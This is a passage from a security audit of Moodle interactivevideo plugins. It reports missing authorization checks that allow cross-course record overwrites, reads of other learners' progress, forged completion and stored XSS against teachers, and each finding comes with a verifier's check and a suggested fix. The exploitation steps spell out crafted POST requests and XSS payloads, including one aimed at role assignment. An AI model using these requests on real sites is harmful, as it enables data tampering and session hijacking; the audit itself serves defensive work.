Result B (overwrite): send id=<any interactivevideo_items.id on the site> instead. base_form.php:171 update_record rewrites that row's id, contextid, type, courseid, cmid, annotationid, hascompletion, start, end, timestamp, timestampassist, title, text1, char3 and advanced — every element this form defines (classes/form.php:70-76 plus base_form::standard_elements). A quiz or H5P interaction in another course is silently converted into a transcript row carrying the attacker's text1, destroying the original interaction's identity.

Delivery timing: locallib.php:97-101 caches items in the MUC 'iv_items_by_cmid' application cache keyed by instance and base_form never invalidates it, so the injected row surfaces on the victim course's next cache miss — the next legitimate save there (mod ajax.php:534-540 update_ivitems_cache), a cache purge, or store eviction. Delay, not prevention.

What the attacker gets: write access to interaction content in any course on the site, plus the text1 sink of finding 2, which turns this into stored XSS in courses the attacker has no role in.

**Suggested fix:** Override both hooks in classes/form.php so authority comes from the object, mirroring the four dynamic forms the mod already fixed (quicksettings_form, reset_form, bulk_upload_form, settings_form) and the pattern proven by tests/dynamic_form_context_test.php. Concretely: derive the context from the item being edited when `id` > 0 (load the interactivevideo_items row, resolve its module via interactivevideo_util::resolve_item_context()) and from `annotationid` when `id` == 0 (interactivevideo_util::resolve_instance_context()); require mod/interactivevideo:edit / :addinstance against THAT context; then force courseid/cmid/annotationid onto the derived values in process_dynamic_submission() instead of trusting the posted ones, and refuse a posted `id` whose row does not belong to the derived instance. Because base_form is shared by fourteen local_iv* plugins, the durable fix belongs in base_form itself (mod open finding #1) — but note the mod's dependants trap: add a new method and delegate with static::, never change a public signature.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Same mechanism and same impact; two supporting details in the write-up are wrong and should be corrected before publishing.

(1) The client-side citation does not exist. local_ivtranscript ships no `amd/src/` at all — the plugin tree is `amd/build/main.min.js` + `.map` only (`ls -R ivtranscript`). There is no `amd/src/main.js:1066` / `:1154`, and no `addAnnotation`/`editAnnotation` in this repo. The "trusts M.cfg.contextid" evidence belongs to the mod, not the content type: interactivevideo/amd/src/type/base.js:519, :617, :648, :749 and interactivevideo/amd/src/editannotation.js:294, :307, :877, :1218, :1900, :2096. Cite those instead.

(2) The sample request is missing the field that makes the submit leg run. core's `dynamic_form::execute()` only reaches `process_dynamic_submission()` when `$form->is_submitted()` is true (dynamic_form.php:73), which depends on `_qf__<formname>` being present in the posted `formdata`; the form identifier here is `local_ivtranscript_form` (`str_replace('\\','_', get_class($this))`). So the payload needs `_qf__local_ivtranscript_form=1` alongside the rest. Without it the call renders HTML and writes nothing.

Worth adding as a strengthening note: the `pro`/licensing gate does not protect this. `classes/main.php:26-52` marks the type `'pro' => true`, and the mod's `get_contenttype_class_map()` filters on the `enablecontenttypes` setting and `can_used()` — but none of that is on this path. core reaches the class by name via `class_exists()` + `is_subclass_of(..., \core_form\dynamic_form::class)` (dynamic_form.php:65), so the form stays callable even on a site where the transcript content type is disabled or unlicensed.

**Severity:** Keep high. It is not critical (requires mod/interactivevideo:addinstance somewhere, i.e. an editingteacher/manager, not any authenticated user), but it is more than "wrongly scoped" medium: the write target is unbounded across the whole site, so it is a genuine cross-course privilege escalation plus a stored-content sink in courses the attacker holds no role in.

Verified every guard on the path; the exact claim holds.

Code confirmed, with line numbers as cited:
- ivtranscript/classes/form.php:26 — `class form extends \mod_interactivevideo\form\base_form`. It defines only `set_data_for_dynamic_submission()` (:31), `process_advanced_settings()` (:43), `definition()` (:66). Neither `get_context_for_dynamic_submission()` nor `check_access_for_dynamic_submission()` is overridden, so both inherit from base_form. Registered as an addressable form at classes/main.php:39 (`'form' => 'local_ivtranscript\\form'`).
- base_form.php:35-38 returns `\context::instance_by_id($this->optional_param('contextid', ...))` — caller-supplied.
- base_form.php:43-45 does `require_capability('mod/interactivevideo:addinstance', ...)` against exactly that caller-supplied context.
- base_form.php:64-69 reads `id`, `contextid`, `courseid`, `cmid`, `annotationid` from request params; base_form.php:212-228 declares all five as plain `hidden` elements in `standard_elements()`, and local_ivtranscript's `definition()` calls `standard_elements(false)` at classes/form.php:70.
- base_form.php:163-179 `process_dynamic_submission()` takes `get_data()` verbatim: `update_record('interactivevideo_items', $fromform)` at :171 when `id > 0`, `insert_record` at :175 when `id == 0`. No ownership check anywhere between the capability check and the write.

Guards that run before it — checked and none of them close the gap:
- moodle 5.2 core: lib/db/services.php:984-989 — `core_form_dynamic_form`, `ajax => true`, no `capabilities` entry, no service restriction.
- lib/form/classes/external/dynamic_form.php:40 takes `form` as PARAM_RAW_TRIMMED; :65 the only gate is `class_exists() && is_subclass_of($formclass, \core_form\dynamic_form::class)` — local_ivtranscript\form satisfies both; :71 instantiates with `$isajaxsubmission = true`; :73-75 runs `process_dynamic_submission()` on a validated submit.
- lib/form/classes/dynamic_form.php:64-71 — the constructor calls `external_api::validate_context($this->get_context_for_dynamic_submission())` then `check_access_for_dynamic_submission()`. Both therefore evaluate the attacker's own context, which is precisely why they pass. `validate_context` is not a second line of defence here; it validates the same attacker-chosen id.
- Validation cannot block it: base_form.php:571-574 `validation()` returns an empty array, and neither `standard_elements()` nor local_ivtranscript's `definition()` adds a server-side required rule to any of the five identity fields (the only `addRule`s in base_form are `'numeric'` client-side rules on requiremintime/requiremintimeview, base_form.php:296, :309, and they are not reached by this form).
- db/access.php:31-40 confirms `mod/interactivevideo:addinstance` is CONTEXT_COURSE with editingteacher + manager archetypes and RISK_XSS — so a single-course teacher is the caller class described, and no enrolment in the victim course is needed.

Delivery of the injected row confirmed: locallib.php:94-99 `get_items()` selects `interactivevideo_items` by `annotationid` (the instance id, per the domain facts) with no context predicate, and ajax.php:109-121 (`get_items`) serves it under `mod/interactivevideo:view`. The MUC claim also holds: locallib.php:97-101 caches by instance and base_form never invalidates — the only invalidation points are ajax.php:170 and ajax.php:534-540 / locallib.php:1726-1729, none of which the dynamic-form write passes through. So the row surfaces on the next cache miss in the victim course; delay, not prevention, as stated.

Cross-check against the mod's own record: this is the base_form flaw already listed as open finding #1 in interactivevideo/CLAUDE.md, and local_ivtranscript is one of the fourteen inheritors. The finding is accurate that it is inherited and never overridden here; it is not a defect introduced by local_ivtranscript's own code, which matters for how the fix is sequenced (fix base_form once, then verify against all fourteen).

</details>

---

### [local_ivvideotrack] ajax.php update_advanced_report: arbitrary overwrite of text1 on any interactivevideo_log row, by row id

**Where:** `ivvideotrack/ajax.php:71-113`  
**Verification verdict:** CONFIRMED (high confidence)

id is a raw row id from the request and report is PARAM_RAW JSON. The handler reads text1 of that row, merges the caller's object into it — and for any key absent from the existing data it takes the caller's value object wholesale ($ex = $value at :98) — then $DB->set_field('interactivevideo_log','text1',...) on that id. Nothing verifies that the row is the aggregate report row it was written for (char1='videotrack', char2='videotrackreport'), that it belongs to an activity the caller may see, or that the caller holds any capability.

**How it fails:** Any authenticated user POSTs action=update_advanced_report with id=<any log row id>, completedvideos=x and report={"k":{"views":1,"timespent":1,"anything":"<attacker html>"}}. Because the merge keeps arbitrary keys from the caller's object, this is an arbitrary-JSON write into any learner's text1 in any course — the same corruption and cross-user stored-XSS primitive as save_log (amd/src/main.js:403-406), reachable without knowing the row's other columns. Aimed at a legitimate report row it also lets any learner inflate the per-track view/timespent/completed counters a teacher reads on the report page (amd/src/main.js:2195-2222), since the counts are pure client-supplied increments.

**Suggested fix:** Take the report row id from the server: look it up by (cmid, annotationid, char1='videotrack', char2='videotrackreport') after resolving the cm from the annotation row and checking mod/interactivevideo:view. Merge only the numeric views/timespent/completed keys of tracks that exist in the interaction's content, discarding everything else.

<details><summary>Independent verification</summary>

**Correction from the verifier:** ajax.php update_advanced_report (ivvideotrack/ajax.php:71-113) lets ANY authenticated user inject arbitrary keys/values into interactivevideo_log.text1 on ANY log row, addressed by raw row id, with no capability check of any kind. The only guards in the file are require_sesskey() (:27) and a bare require_login() (:28) — no course, no cm, no context, and the plugin ships no db/access.php at all, so it declares no capabilities. $id (:72) goes straight into $DB->set_field(..., ['id' => $id]) (:111); nothing checks char1='videotrack'/char2='videotrackreport', annotationid, userid, or that the row belongs to an activity the caller may see. Two corrections to the original write-up: (1) the write only lands when the target row's text1 decodes to a JSON OBJECT — non-JSON text, a JSON array, or a scalar all make the property assignment at :108 throw (verified in-container on PHP 8.3 and 8.4; null does not auto-vivify in PHP 8), and an empty text1 already breaks out at :81 — so the primitive is arbitrary-key injection into any JSON-object text1, not a universal overwrite; that shape is exactly what videotrack's own report and progress rows use, along with H5P resume state and analytics watch data. (2) Poisoning the aggregate REPORT row does not give XSS — video-item-menu.mustache:90-92 and :103-104 render {{ucompleted}}/{{views}}/{{timespent}} escaped. The XSS lands through a per-user PROGRESS row instead: main.js:1025 reads progressdetails[item.id].last out of text1 and main.js:402-406 (createDummyEpisode, not save_log — save_log is at main.js:306, so the original 403-406 citation was mislabelled) interpolates it into data-last="${video.last}" inside a jQuery .append() HTML string.

**Severity:** Keep high; arguably critical under the stated rubric. The rubric's critical bar is "any-authenticated-user write across courses", which this literally meets — no enrolment, no capability, no context validation, and row ids are sequential integers. It stays defensible at high only if severity is weighted by impact, since the outcome is data tampering plus a chained stored XSS rather than privilege escalation.

VERIFIED, claim by claim, against ivvideotrack (release 1.3.1, version 2026080500, supported [400,502]; version.php:28-31). Note the repo ships no amd/src — the JS line numbers below are from the original source recovered out of amd/build/main.min.js.map (sourcesContent, 2439 lines), which is what the cited amd/src/main.js line numbers refer to.

Guards that run before the sink — every one of them read:
- ajax.php:25-30: define('AJAX_SCRIPT'), require config.php, require_sesskey(), require_login() with NO arguments, then the action switch. require_login() bare requires only a site session; it never touches a course or module, and does not reject guests.
- No db/access.php exists (db/ holds only install.php and uninstall.php), so the plugin defines no capability to check.
- No web-service definition is involved — this is a hand-rolled ajax.php, not db/services.php, so there are no service flags to constrain it.

Claim-by-claim:
- "id is a raw row id from the request" — TRUE. ajax.php:72 required_param('id', PARAM_INT), used verbatim at :78-80 (get_field) and :111 (set_field). No ownership, activity, or type predicate anywhere.
- "report is PARAM_RAW JSON" — TRUE, ajax.php:73, json_decode at :76.
- "for any key absent from the existing data it takes the caller's value object wholesale ($ex = $value at :98)" — TRUE and executed. I ran the exact merge logic (ajax.php:92-109) in m502-webserver-1 (PHP 8.4.24) against a JSON-object text1: attacker-supplied properties `last` and `evil` that the code never names survive verbatim into the stored JSON, alongside the forced `completed`. For a key already present, only views/timespent are incremented (:95-96) and other properties are left alone — so the wholesale path does require the key be absent, exactly as the finding states.
- "$DB->set_field('interactivevideo_log','text1',...) on that id" — TRUE, ajax.php:111.
- "Nothing verifies the row is the aggregate report row, belongs to an activity the caller may see, or that the caller holds any capability" — TRUE. Contrast with the sibling action get_advanced_report (:48-56), which at least filters on char1/char2/annotationid; update_advanced_report keys on id alone.
- $DB->get_field default strictness is IGNORE_MISSING (confirmed at public/lib/dml/moodle_database.php:1708 in the m502 container), so a nonexistent id returns false and takes the harmless :81-89 branch rather than throwing.

Exploitation path, corrected and concrete:
Any user with a session (enrolment irrelevant; a logged-in guest passes the bare require_login() too) POSTs to /local/ivvideotrack/ajax.php with their own sesskey, action=update_advanced_report, completedvideos=7, id=<target log row id, sequential and trivially enumerable>, and report={"7":{"views":1,"timespent":1,"last":"x\" onerror=alert(1) y=\"","evil":"<img src=x>"}}. Two outcomes:
1. Aimed at a legitimate videotrack report row: the per-track view/timespent/completed counters a teacher reads are pure client-supplied increments (:95-96, :101-107), read back in displayReportView at main.js:2195-2222 — so any learner can inflate them arbitrarily. No XSS here, the template escapes.
2. Aimed at another learner's videotrack progress row, choosing a video id that learner has not yet watched (so the key is absent and :98 stores the object wholesale): the victim's next load hits main.js:1025 (item.last = progressdetails[item.id].last) and main.js:402-406, which interpolates that value unescaped into data-last="${video.last}" inside a jQuery .append() — stored XSS against another user, in another course, from a caller holding no capability there.

Attempted refutations that failed: no service-definition gate (not a WS); no form access check (not a form); the only callers, main.js:366-400 (updateAdvancedReport) and main.js:193-207, are ordinary client code that establishes nothing server-side; AJAX_SCRIPT means the PHP Error on a non-object text1 returns HTTP 200 with an error body rather than a 500, so probing for writable rows is quiet.

</details>

---

### [local_ivvideotrack] ajax.php get_log: reads any user's watch log in any activity, and creates log rows attributed to other users

**Where:** `ivvideotrack/ajax.php:114-138`  
**Verification verdict:** CONFIRMED (high confidence)

cmid, userid, annotationid and completionid are all request parameters used directly as the lookup key, and the whole row is echoed as JSON. When no row matches, the handler INSERTS one carrying the caller-supplied userid, cmid, annotationid and completionid. No capability check and no ownership check.

**How it fails:** Read: any authenticated user POSTs action=get_log with userid=<victim> and cmid=<any instance id> and receives that learner's row — text1 (per-track position, percentage, view counts, time spent), text2, char2 and, notably, its row id and completionid, which is the key needed to drive the save_log and update_advanced_report writes above. Write: naming a userid/cmid pair with no existing row creates one attributed to the victim; because classes/ivcompletion.php:61-115 treats the mere existence of a videotrack log row as satisfying the 'watchtrack' completion rule when no sub-rule is configured (:80-82), planting a row makes core mark the activity complete for that victim at the next completion recompute — completion forgery for another user, in a course the attacker need not be enrolled in.

**Suggested fix:** Derive the cm from cmid via get_coursemodule_from_instance, require_login on it, and only ever serve/create the row for $USER->id unless the caller holds mod/interactivevideo:viewreport on that context. Verify the annotation row belongs to that instance.

<details><summary>Independent verification</summary>

**Correction from the verifier:** ajax.php get_log (ivvideotrack/ajax.php:114-138) has no capability and no ownership check: it reads and returns any user's videotrack log row in any activity, and mints a new row attributed to a caller-supplied userid. The completion-forgery step is real but does NOT work by mere row existence as stated: the cited ivcompletion.php:80-82 "empty rule returns true" branch is unreachable, so forgery requires the chained save_log write (ajax.php:139-145) setting text2 to all-completed tracks, on an activity where the teacher selected a watchtrack sub-rule.

**Severity:** Keep high. (The write half literally matches the rubric's "critical = any-authenticated-user write across courses", but what is written is low-value watch-progress data and the escalation to completion needs a second call, so high is the fair call.)

GUARDS THAT RUN BEFORE THE CODE — all checked, none blocks the claim:
- ivvideotrack/ajax.php:25-30 is the entire preamble: define('AJAX_SCRIPT'), require_sesskey(), require_login() with NO course/cm argument, then a bare switch on action. require_login() with no arguments establishes only a site session — it performs no enrolment check, no context validation and no capability check. The plugin ships no db/access.php at all (only db/install.php and db/uninstall.php), so there is no capability it could have checked. There is no external/ service definition and no form access check in the path; ajax.php is a directly-reachable script.
- No caller-side guard exists either: main.js (recovered from amd/build/main.min.js.map:167-180) sends cmid/userid/annotationid/completionid straight from the player, i.e. these are ordinary POST fields, not signed or derived.

READ HALF — CONFIRMED EXACTLY AS CLAIMED.
ajax.php:119-124 does $DB->get_record('interactivevideo_log', ['cmid' => $cmid, 'userid' => $userid, 'char1' => 'videotrack', 'annotationid' => $annotationid]) with all four values taken verbatim from required_param at :115-118, and :137 echoes json_encode($log) — the WHOLE row. Per the mod's db/install.xml the row carries id, userid, cmid, annotationid, completionid, char1-char6, text1-text3, timecreated, timemodified. Field semantics verified against the AMD source: text1 is the per-track progress map ({last, pct, completed, views, timespent} — main.js:238, 255-271, 636), text2 is the track list with completed/required flags (main.js:298-302), char2 is the last-watched track id (main.js:297). Since cmid here is the interactivevideo INSTANCE id, any authenticated user can enumerate instance ids and read any learner's watch progress in any course, enrolled or not, plus that row's id and completionid.

WRITE HALF — CONFIRMED. ajax.php:125-136: when no row matches, it inserts one with the caller's userid, cmid, annotationid and completionid. Every column in interactivevideo_log is either nullable or has DEFAULT 0 (db/install.xml), so the insert cannot fail on a NOT NULL constraint — the row is created and its id returned at :137.

WHERE THE FINDING IS WRONG — the completion-forgery mechanism.
The claim that a bare planted row completes the activity rests on ivcompletion.php:78-82 (empty $watchtrackrule returns true). That branch is unreachable through core's completion path:
- mod_interactivevideo/lib.php:617-623 copies extendedcompletion into customdata['customcompletionrules'][$rule], so watchtrack's value there is exactly the select value from ivmform.php:54-64 ('', 'any', 'required', 'all').
- core's activity_custom_completion::get_available_custom_rules() (public/completion/classes/activity_custom_completion.php:101-113) admits a rule only when !empty($customdata['customcompletionrules'][$rule]), and get_overall_completion_state() (:119-131) iterates ONLY over available rules.
- mod_interactivevideo/classes/completion/custom_completion.php:69-71 additionally throws if the rule is not available, and :154-158 is the only caller of the subplugin's get_state.
So watchtrack reaches ivcompletion::get_state only when its value is 'any'/'required'/'all' — never empty. With a sub-rule set, a freshly planted row has text2 = NULL and ivcompletion.php:84-86 returns false. A bare row completes nothing.

THE CHAIN THAT DOES WORK (and still starts at get_log):
1. POST action=get_log with the victim's userid, the target instance id and an annotationid — obtain (or mint) the row and read its id.
2. POST action=save_log (ajax.php:139-145) with logdata = {"id":<that id>,"text2":"[{\"id\":..,\"completed\":true,\"required\":true}, ...]"}. save_log does $DB->update_record on a caller-supplied object with no ownership check whatsoever.
3. ivcompletion::get_state then returns true under 'any', 'all' and 'required' alike (:90-113), and core marks the activity complete for the victim at the next update_state (e.g. their next visit to the activity).
get_log remains load-bearing in this chain because it is what discloses/creates the row id that save_log needs, and it is what attributes a brand-new row to the victim.

Files/lines: ajax.php:25-30, :114-138, :139-145; classes/ivcompletion.php:61-115 (esp. 68-72, 78-86, 90-113); classes/ivmform.php:54-64, :78-82; interactivevideo/lib.php:617-623; interactivevideo/classes/completion/custom_completion.php:65-71, :154-158; moodle 5.1 core: completion/classes/activity_custom_completion.php:101-131.

</details>

---

### [local_ivvideotrack] ajax.php get_completiondetails: reads any user's completion detail JSON in any activity

**Where:** `ivvideotrack/ajax.php:146-154`  
**Verification verdict:** CONFIRMED (high confidence)

cmid and userid come from the request and are used as the sole key into interactivevideo_completion; the completiondetails field is echoed. No capability check, no context derivation, no ownership check.

**How it fails:** Any authenticated user POSTs action=get_completiondetails with cmid=<any interactivevideo instance id> and userid=<any user id> and reads that learner's per-interaction completion record — which interactions they completed, when, and the XP each was worth — for any activity on the site, with no enrolment in the course. Instance ids are small sequential integers, so the endpoint enumerates the whole site's learner progress.

**Suggested fix:** Delete it (the plugin's JS never calls this action either) or resolve the cm from cmid and require mod/interactivevideo:viewreport on that context for any userid other than $USER->id.

<details><summary>Independent verification</summary>

**Severity:** Consider raising to critical. By the stated rubric ("any-authenticated-user write/read across courses") this qualifies literally: no capability of any kind is required, only a session. Keeping it at high is defensible only if severity weights data sensitivity — the disclosure is per-interaction progress metadata rather than credentials or content.

CONFIRMED as written; the exact claim holds at the cited location.

Guards checked, all of which fail to constrain the read:
- ajax.php:25-28 are the file's ONLY guards: define('AJAX_SCRIPT', true), require_sesskey(), and a bare require_login() with no course/cm/context argument. There is no per-case guard anywhere in the 188-line file, and no has_capability/require_capability call in it at all.
- ajax.php:146-154: $cmid and $userid are required_param(PARAM_INT) and are used verbatim as the complete key into interactivevideo_completion; $DB->get_field(...) result is echoed via json_encode. No context derivation, no get_coursemodule_from_instance, no comparison against $USER->id.
- Since interactivevideo_completion.cmid is the INSTANCE id (given), the (cmid, userid) pair names exactly one learner's completion row site-wide. Nothing in the lookup is course-scoped, so cross-course/cross-user reads need no enrolment.

Payload sensitivity verified rather than assumed: completion detail entries are constructed at interactivevideo/amd/src/type/base.js:1102-1122 carrying id, hasDetails, xp, percent, duration, timecompleted and reportView. The claim's "which interactions they completed, when, and the XP each was worth" is accurate.

Refutation attempts that failed:
1. No wrapping caller supplies a check. The plugin ships NO amd/src directory (only amd/build), and grep -rl over the whole plugin finds the string get_completiondetails in ajax.php alone — the plugin's own JS never invokes this action. It is dead code from the plugin's perspective but fully live over HTTP, which removes a potential guard rather than adding one.
2. require_login() with no arguments does not scope anything and admits a guest session; sesskey() is issued to any session including guest. So the precondition is weaker than "authenticated user with an account", not stronger.
3. No web service definition, form access check, or router-level gate exists — this is a plain top-level script at /local/ivvideotrack/ajax.php.

Minor precision points for the write-up (do not change the verdict):
- When no row matches, get_field returns false and the endpoint echoes "false", which also makes it an existence oracle for (instance, user) pairs.
- The response is the JSON-encoded string of the stored JSON array (double-encoded), not a decoded structure.

SEPARATE, MORE SEVERE FINDING IN THE SAME FILE, not covered by this one and worth raising on its own: ajax.php:155-185 (case 'update_progress') is the WRITE half of the identical unguarded (cmid, userid) key. It reads completiondetails for an arbitrary (instance, user), splices in caller-supplied PARAM_RAW $progress keyed by a caller-supplied $interactionid, and set_field's it back — with no capability check, no ownership check, no XP clamping against get_completion_items(), and without holding interactivevideo_util::get_completion_lock(). That is an any-authenticated-user cross-course write to another learner's graded progress, bypassing every server-authoritative XP control that mod locallib.php save_progress() enforces at :600-615.

</details>

---

### [local_ivvideotrack] ajax.php update_state: recomputes and writes the caller's activity completion for an arbitrary interactivevideo instance, with completion evaluated against a course the caller names

**Where:** `ivvideotrack/ajax.php:33-47`  
**Verification verdict:** CONFIRMED (high confidence)

interactivevideo, courseid and userid are request parameters. The cm is resolved from the instance id with get_coursemodule_from_instance (return value never checked for false), while the completion_info is built from a stdClass carrying only the caller's courseid (:40-42) — so the course used to gate completion is never verified to be the cm's own course. There is no require_login($course,$cm), no capability check, and no check that the caller is enrolled or is the userid they pass. $overallcomplete is also undefined when $cm->completion <= 1, so the response echoes an undefined variable.

**How it fails:** Any authenticated user POSTs action=update_state with interactivevideo=<any instance id> and courseid=<a course whose enablecompletion is on> to force a completion recalculation and write for themselves on an activity in a course they are not enrolled in. Chained with the two unauthenticated log primitives above it becomes self-completion on demand: call get_log to have the server create a videotrack log row for yourself on the target instance, call save_log to set its text2 to a tracks array with completed:true, then call update_state — classes/ivcompletion.php:61-115 evaluates 'watchtrack' from exactly that row and returns true, and the activity is marked complete.

**Suggested fix:** Resolve the cm from the instance, take $cm->course as the course (get_course($cm->course)), require_login($course, true, $cm), and only ever act for $USER->id. Check the get_coursemodule_from_instance result and initialise $overallcomplete.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivvideotrack/ajax.php:33-47 (update_state) resolves the course module from a caller-supplied interactivevideo instance id with get_coursemodule_from_instance() (:37, return value never checked for false) and then builds completion_info from a stdClass carrying only the caller's courseid (:40-42). completion_info::is_enabled() (lib/completionlib.php:296-320, identical on 4.5 and 5.2) loads that named course via get_course() and gates on ITS enablecompletion, then returns $cm->completion — the cm's own course is never compared to $courseid. The file's only guards are require_sesskey() and a bare require_login() at :27-28: no require_login($course,$cm), no capability check, no enrolment or uservisible check. update_state($cm) (:43) is called with no userid, so core defaults to $USER->id (completionlib.php:604) and internal_set_data() (:1238) writes course_modules_completion/course_modules_viewed for the target cm, then aggregates course-completion criteria against $this->course_id — the caller-NAMED course, not the cm's. internal_get_state($cm, $userid, null) (:44) additionally computes and echoes the completion state of an ARBITRARY caller-supplied userid, a cross-user read. $overallcomplete is undefined when $cm->completion <= 1 and is echoed regardless (:46). CORRECTIONS to the original wording: (a) the chained log primitives get_log (:110-136) and save_log (:137-142) are NOT unauthenticated — require_login()+require_sesskey() at :27-28 cover every action, so they are any-authenticated-user primitives; (b) the completion WRITE is the caller's own, not an arbitrary user's — the caller-supplied userid only reaches the echoed read; (c) the write flips to COMPLETE only if the target activity's available custom rules are satisfied, e.g. when watchtrack is the operative rule, since mod_interactivevideo custom_completion::get_state (classes/completion/custom_completion.php:152-157) ANDs completionpercentage/watchtillend, which read interactivevideo_completion rather than the log.

**Severity:** none — high confirmed

Verification performed: read the whole of ivvideotrack/ajax.php (all guards are the two lines at :27-28; no per-action checks in any branch), classes/ivcompletion.php:61-115, mod_interactivevideo classes/completion/custom_completion.php:35-160, and core lib/completionlib.php on both moodle 4.5 core: lib/completionlib.php and moodle 5.2 core: lib/completionlib.php (is_enabled :296, update_state :575/:580, internal_get_state :685, get_data :1008, internal_set_data :1238).

Refutation attempts that failed: (1) is_enabled() does not re-derive the course from the cm — it calls get_course($this->course_id) on the caller's id, so a course the caller names purely to satisfy enablecompletion works. (2) update_state()'s only capability gate is user_can_override_completion(), reached solely when $override is true; this call passes the default false. (3) get_data()/internal_get_state() route through cm_info::create($cm, $userid) and get_fast_modinfo($cm->course, $userid), which build modinfo for a non-enrolled user without throwing and without consulting uservisible. (4) The AMD caller is irrelevant — the endpoint is directly POST-reachable.

Practical exploit, restated accurately: any authenticated user (sesskey obtainable from any page) POSTs to /local/ivvideotrack/ajax.php with action=get_log to have the server insert an interactivevideo_log row with char1='videotrack' for their own userid against a target interactivevideo instance in a course they are not enrolled in; action=save_log with a crafted logdata JSON to set that row's text2 to a tracks array with completed:true (update_record takes arbitrary fields on an arbitrary row id); then action=update_state with interactivevideo=<target instance>, courseid=<any course whose enablecompletion is on>, userid=<self>. Requires the target cm to have COMPLETION_TRACKING_AUTOMATIC ($cm->completion > 1 at :38). Result: course_modules_completion is written for the attacker on an activity outside their courses, and course-completion criteria are aggregated for the named course. Separately, passing another user's id in the userid parameter echoes that user's computed completion state back in the response body.

The finding also matches the fleet's recurring defect class exactly: the object being written (the cm, derived from an instance id) and the object the gate is evaluated against (a course named independently by the caller) are two different caller-supplied ids.

</details>

---

### [local_ivvideotrack] Stored XSS in the teacher's report: learner-supplied reportView is interpolated unescaped into renderReportView

**Where:** `ivvideotrack/amd/build/main.min.js.map (embedded amd/src/main.js):1443-1465 (reportView built at 837-846, sent at 1353 and 1389)`  
**Verification verdict:** CONFIRMED (high confidence)

renderReportView does `let reportdata = JSON.parse(details.reportView || '{}')` and then builds an HTML string with template literals, inserting `${reportdata.count}` (:1458) and `${reportdata.xp}` (:1459) with no escaping, plus `${completiontime}` inside a single-quoted title attribute that also carries data-html="true" (:1450-1456). details.reportView is whatever the client sent: toggleCompletion (:1353) copies details.reportView into completionDetails and posts it as completiondetails to mod ajax.php save_progress, which stores the entry verbatim.

**How it fails:** A student in the course opens the activity, and instead of letting the module post the generated value (:841-845), replays the save_progress request with completiondetails containing reportView='{"completed":true,"count":"<img src=x onerror=fetch(`/`+`admin/roles/assign.php...`)>","xp":0}'. mod's save_progress validates the interaction id and clamps xp but does not inspect reportView. When a teacher opens the activity report and the videotrack column is rendered, the payload executes in the teacher's session — session riding with mod/interactivevideo:edit and whatever else the teacher holds. The tooltip title attribute is a second sink for the same value via data-html=true.

**Suggested fix:** Escape every value taken out of reportdata before concatenation (core/templates' escape helper, or build the cell from a Mustache template with double-stash), and treat reportView as untrusted learner input regardless of the fact this plugin's own JS generates it.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Stored XSS in the teacher's report: local_ivvideotrack's renderReportView interpolates the learner-supplied reportView payload unescaped into element content.

Verified chain:
- SINK: ivvideotrack/amd/build/main.min.js.map (embedded amd/src/main.js) :1445 `let reportdata = JSON.parse(details.reportView || '{}')`, then :1458 `${reportdata.count}` and :1459 `${reportdata.xp}` are concatenated into a raw HTML string with no escaping. Both land in ELEMENT CONTENT, after the `title='...'` attribute has already closed at the end of :1456.
- SOURCE: :841-845 builds reportView as JSON.stringify({xp, completed, count}); :1353 copies details.reportView into completionDetails unchanged; :1389 POSTs it as `completiondetails` to mod/interactivevideo/ajax.php action=save_progress.
- STORAGE: mod ajax.php:206 reads it PARAM_RAW. locallib.php save_progress validates ONLY that `id` is numeric and is a real gradable interaction of this activity (:598-609) and clamps `xp` (:610-616). `reportView` is never inspected, is appended verbatim at :660 and written at :663.
- READ-BACK: locallib.php get_report_data_by_group selects `ac.completiondetails` raw (both SELECT lists, ~:934 and ~:948) with no format_text()/s()/clean_param().
- RENDER: mod amd/src/report.js:349-398, a DataTables column `render` callback whose return value DataTables writes as HTML. :378 dispatches to `module.renderReportView(theAnnotation, details, {...})` for the videotrack column. If the AMD module were absent, the fallback at :385 interpolates `${reportView}` raw as well, so both branches are sinks.

EXPLOITATION (holds as stated): a student enrolled in the course replays the save_progress POST with completiondetails = {"id":<real videotrack interaction id>,"xp":0,"reportView":"{\"completed\":true,\"count\":\"<img src=x onerror=...>\",\"xp\":0}"}. The `id` must name a genuine gradable interaction of that activity and `xp` is clamped, but neither guard touches reportView. When any user with mod/interactivevideo:viewreport opens report.php and the videotrack column renders, the payload executes in their session.

CORRECTION to the original claim: the `title` attribute (:1450-1456) is NOT a second sink for the same value. `completiontime` is `new Date(details.timecompleted).toLocaleString()` (:1446), which can only produce a locale date string or "Invalid Date" — no markup survives it — and `reportdata.completed` is used only as a ternary condition. The `data-html="true"` observation is therefore not exploitable here; the injection is element-content only.

ADDITIONAL, same lines: mod report.js:366-370 calls `details.reportView.replace(...)` on Bootstrap 5 sites with no type guard, so a learner storing a non-string reportView (e.g. an object or number) throws inside the DataTables renderer and breaks the entire report table for every instructor — a low-effort denial of the report view via the same unvalidated field.

**Severity:** keep high — the rubric's "stored XSS reachable by a low-privilege user" line reads as medium, but this is a student-to-teacher session-riding escalation into capabilities the student does not hold, and it is the same defect class the repo's own audit already ranked high for plugins/contentbank/amd/src/util.js:354. Ranking the two differently would be inconsistent.

Refutation attempts that FAILED to break the finding:
1. Server-side sanitisation — none exists. save_progress (locallib.php:597-616) validates only `id` and clamps `xp` on the completion object; `reportView` is a sibling property that survives the json_encode round-trip at :615 untouched, and survives entirely when `xp` is unset (raw client string appended at :660).
2. Read-path escaping — get_report_data_by_group selects completiondetails raw in both SELECT lists; grepping the surrounding 200 lines finds no format_text, s(), or clean_param applied to it.
3. Sink is not HTML — refuted: report.js:349 registers a DataTables column `render` function; DataTables writes the returned display string as cell innerHTML. The fallback branch at :385 confirms the authors treat the return value as HTML.
4. Column never renders — refuted: local_ivvideotrack/classes/main.php:26 `class main extends \ivplugin_richtext\main` with `'hascompletion' => true` (:38), so videotrack is a gradable interaction and gets a report column; get_completion_items therefore accepts its id at locallib.php:607.
5. reportView not attacker-controlled — refuted: it is a plain client field with no server-side regeneration. The module normally generates "N / M" for `count`, but nothing forces that; a student can POST to mod/interactivevideo/ajax.php directly with their own sesskey.
6. The forked mod hardened this — refuted: the fork's save_progress hardening (instance-context derivation, gradable-id check, xp clamp, completion lock) is all about authorisation and grade integrity; none of it reads reportView.

Line numbers cited in the finding were checked against the sourcesContent extracted from main.min.js.map (2439 lines) and match exactly: renderReportView 1443-1465, reportView built 837-846, assigned 1353, POSTed 1389.

